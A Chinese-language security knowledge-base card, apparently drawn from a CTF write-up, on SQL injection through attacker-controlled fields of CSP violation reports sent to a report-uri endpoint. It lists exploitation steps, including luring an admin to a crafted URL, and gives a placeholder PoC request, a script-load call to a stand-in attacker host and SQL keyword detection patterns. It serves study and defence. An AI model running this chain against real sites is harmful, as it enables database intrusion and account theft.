---
id: web-generic-sqli-csp-report-uri-document-uri-blocked-uri-injection
title: CSP 违规报告 SQL 注入：report-uri 收到的 document-uri/blocked-uri/violated-directive 由攻击者可控，构造违规页面 URL 把注入载荷随 csp-report 送进后端库取账号
type: scenario
domain: web
path: web/generic/sqli
technique: csp-violation-report-fields-sqli
tags:
- web
- sqli
- csp
- csp-report
- report-uri
- document-uri
- blocked-uri
- browser-report
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-22'
updated: '2026-12-22'
verification:
  verified_by: verifier-V1512
  verified_at: '2026-12-22T07:09:14+08:00'
  notes: 已对照原文核对：CSP report-uri 上报的 csp-report 中 document-uri/blocked-uri/violated-directive 三处注入点、注入得到账号并登录后台取 Flag 的结论与原文一致；原文未贴具体 SQL payload 与 /report 后端代码，PoC 中注入串为占位示意，未复跑；11 张外链图未本地化。
url: /docs/web/generic/sqli/web-generic-sqli-csp-report-uri-document-uri-blocked-uri-injection/
draft: false
kb_aliases:
- CSP report 注入
- report-uri SQL 注入
- csp-report 字段注入
- document-uri 注入
- blocked-uri 注入
- CSP 违规报告利用
---

## 一句话结论

CSP 响应头里常带 `report-uri /report`：页面违反 CSP 时浏览器会自动向该地址 POST 一份 `application/csp-report` JSON。报告中的 `document-uri`（违规页面 URL）、`blocked-uri`（被拦截的外部资源 URL）、`violated-directive` 等字段都由攻击者通过构造违规 URL 控制；若后端把这个 JSON 的字段直接拼进 SQL 记录违规报告，攻击者就能把 SQL 载荷放进 `document-uri` 或 `blocked-uri`，让管理员浏览/系统收录违规报告时触发注入，从数据库取出账号并登录后台。

## 原理

- **CSP report-uri 机制**：CSP 策略里 `report-uri <uri>` 告诉浏览器：当页面发生违规（如加载不在白名单的外部脚本/图片、内联脚本被禁等）时，向 `<uri>` 发送一份 `Content-Type: application/csp-report` 的 POST，body 是 JSON 对象 `{"csp-report":{...}}`，包含 `document-uri`、`referrer`、`violated-directive`、`effective-directive`、`original-policy`、`blocked-uri`、`line-number`、`column-number`、`source-file`、`status-code`、`script-sample` 等字段。
- **攻击者对字段的控制**：
  - `document-uri` = 发生违规的页面完整 URL。攻击者构造带查询串的页面地址（如 `/?error=<注入内容>`）并触发一次 CSP 违规，该 URL 原文（可含 SQL 元字符）会进入 `document-uri`。
  - `blocked-uri` = 被 CSP 拦截的资源地址。攻击者让页面尝试加载自己控制的外部资源 URL（如带路径/查询串的脚本地址），即可控制其内容。
  - `violated-directive` 取决于被触发的指令（如 `script-src`），攻击者对组合也有一定控制。
- **为什么能打到 SQL**：违规报告接口 `/report` 通常将收到的 JSON 解析后入库（记录违规日志供管理员查看）；若后端把这些字符串未参数化地拼进 SQL，`document-uri`/`blocked-uri` 里的单引号等即可闭合注入。由于报告是浏览器自动发出的（受害者/管理员访问违规页面时触发），攻击者可被动地让系统/管理员“自己”把注入载荷提交过来。
- **触发方式**：对含 `document-uri` 反射的页面（如 `?error=...`）构造会违反 CSP 的 URL（原题中 `error` 参数注入脚本并请求外部 `$.getScript('http://…')`，因不在 CSP 白名单而违规），浏览器发出 `/report` 请求并把整条 `document-uri` 带入；或者直接把遇到违规的页面 URL 交给管理员/爬虫访问。
- **结果**：原文用 `document-uri` 等注入点执行“普通注入”，注入获得两个账号，其中一个密码可解密，登录后拿到后台 Flag。
- **边界**：需要目标 CSP 配置了 `report-uri`（或 `report-to` 且后端同样入库）、报告字段确实进入 SQL 且未参数化/过滤；若后端不落库或做了参数化/转义，则注入不成立；`document-uri` 的长度受浏览器/URL 限制，但足够放常规注入载荷。

## 触发条件

- 目标站点响应 CSP 头且包含 `report-uri`（如 `report-uri /report`，原题 `original-policy` 中可见）；
- 后端违规报告接收接口（如 `POST /report`）把 `csp-report` JSON 的字段（至少 `document-uri`、`blocked-uri`、`violated-directive` 之一）未过滤/未参数化地写入 SQL；
- 页面存在可控 URL 反射点（如 `?error=`），攻击者能把含 SQL 载荷的 URL 作为 `document-uri` 或 `blocked-uri` 触发违规；
- 需要受害者/管理员（或系统爬虫）访问违规 URL，使浏览器自动发出 `csp-report` 请求；报告入库后在后端查询/后台展示时触发注入；
- 数据库账号结果可通过登录或其他回显被攻击者利用。

## 利用步骤

1. 查看响应头 CSP，确认是否存在 `report-uri <path>`（原文为 `report-uri /report`）。
2. 构造一个会违反 CSP 的页面 URL：如页面反射 `error` 参数，则放入 `</script><script>...` 等脚本触发浏览器请求不在白名单的外部资源（原文用 `$.getScript('http://<attacker>')`）。
3. 让浏览器发出 `POST /report`（Service Worker/正常访问即可自动发），确认请求体 `csp-report` 的 `document-uri` 含恶意 URL、`blocked-uri` 含外部资源地址、`violated-directive` 为触发指令。
4. 把 SQL 注入载荷放进可控字段：`document-uri`（把注入串放在页面 URL 的查询参数中）或 `blocked-uri`（外部资源 URL 的路径/参数中）；也可尝试 `violated-directive`。
5. 再次触发违规报告（或诱使管理员/后台流程处理报道），观察后端响应/报错/时间差异或后台数据变化，确认注入可利用。
6. 按常规 SQL 注入手法（报错/布尔/联合/时间盲注）dump 用户表拿到账号密码；原文获得两个账号，其中一个密码可解密，用其登录后台读取 Flag。
7. 若报告只在后台页面展示，可把触发违规的 URL 提交到管理员会查看的位置（原文通过前台可提交 URL 的入口诱导管理员访问）。

## PoC

CSP 违规报告请求样例（原文抓到的 `/report` 请求形态，Host 等用占位符；`document-uri`、`blocked-uri`、`violated-directive` 为可注入字段）：

```http
POST /report HTTP/1.1
Host: <target>
Content-Type: application/csp-report
Origin: http://<target>

{"csp-report":{"document-uri":"http://<target>/?error=<SQLi-payload>","referrer":"","violated-directive":"script-src","effective-directive":"script-src","original-policy":"default-src 'self'; ...; report-uri /report","disposition":"enforce","blocked-uri":"http://<attacker>/<SQLi-payload>","line-number":4,"column-number":27989,"source-file":"https://cdnjs.cloudflare.com/ajax/libs/jquery/1.12.4/jquery.min.js","status-code":200,"script-sample":""}}
```

在页面中触发违规的示意（原文用外链脚本触发 `script-src` 违规）：

```javascript
// 页面 URL 的 error 参数已反射进脚本；触发请求不在 CSP 白名单的外部脚本
$.getScript('http://<attacker>/x');
```

说明：原文未贴出具体 SQL 注入 payload（“普通注入，我就不多说了”）与 `/report` 后端代码，上例中的 `<SQLi-payload>` 需按报错/布尔反馈调整；原文称 `document-uri`、`blocked-uri`、`violated-directive` 三处均可注入。本卡按原文描述验证其链路，未复跑。

## 变体与关联

- 变体（可用字段）：`document-uri`（页面 URL 可控最直接）、`blocked-uri`（外部资源 URL 可控）、`violated-directive`（触发指令相关）；此外 `source-file`、`script-sample` 也可能可控但依赖浏览器。
- 变体（触发渠道）：用 XSS 注入（参见 [[web-generic-xss-chrome-xss-auditor-br-regex-script-breakout-bypass]]）自动加载外链触发 CSP 违规；或把违规 URL 发给管理员/爬虫访问；`report-to`（Reporting API）若后端同样入库也可类比。
- 关联 [[web-generic-xss-csp-report-uri-claim-injection]]：同样与 CSP `report-uri` 有关，但该卡是 JWT claim 拼进 CSP 头造成指令注入；本卡是浏览器向 `report-uri` 上报的 `csp-report` JSON 字段进入后端 SQL。
- 关联 [[web-generic-xss-csp-navigation-location-meta-refresh-exfil]]：同题的 XSS 外带通道（CSP 不限制导航）用于拿到管理员 Cookie/后台地址。
- 边界：后端参数化查询/过滤、不落库、或只记录固定字段时注入不成立；若报告接口只对某些字段做截断/转义，需要逐个字段测试；CSP 未配置 `report-uri` 时无此攻击面。

## 检测与防御

- **防御**：`csp-report` 的字段全部按不可信输入处理，使用参数化查询/预编译写入 SQL；对 `document-uri`、`blocked-uri` 做 URL 解析与长度限制（只保留协议/主机/路径），不直接落原串；报告接口限制请求体大小与频率，入库前过滤 SQL 元字符（但参数化才是根本）。
- **检测**：`/report` 请求体中出现 `'`、`union`、`select`、`sleep`、`--` 等 SQL 关键字或异常长 `document-uri`/`blocked-uri`；`application/csp-report` 请求来自非正常页面/批量 IP；SQL 报错日志中出现 `csp-report` 相关字段值；发生 CSP 违规后紧跟 `/report` 412/414/异常错误。
- **审计**：检查 CSP `report-uri` 后端代码是否拼接 SQL、是否对 JSON 字段做白名单与类型校验；也可把 `report-uri` 指向独立日志服务以减少注入面。
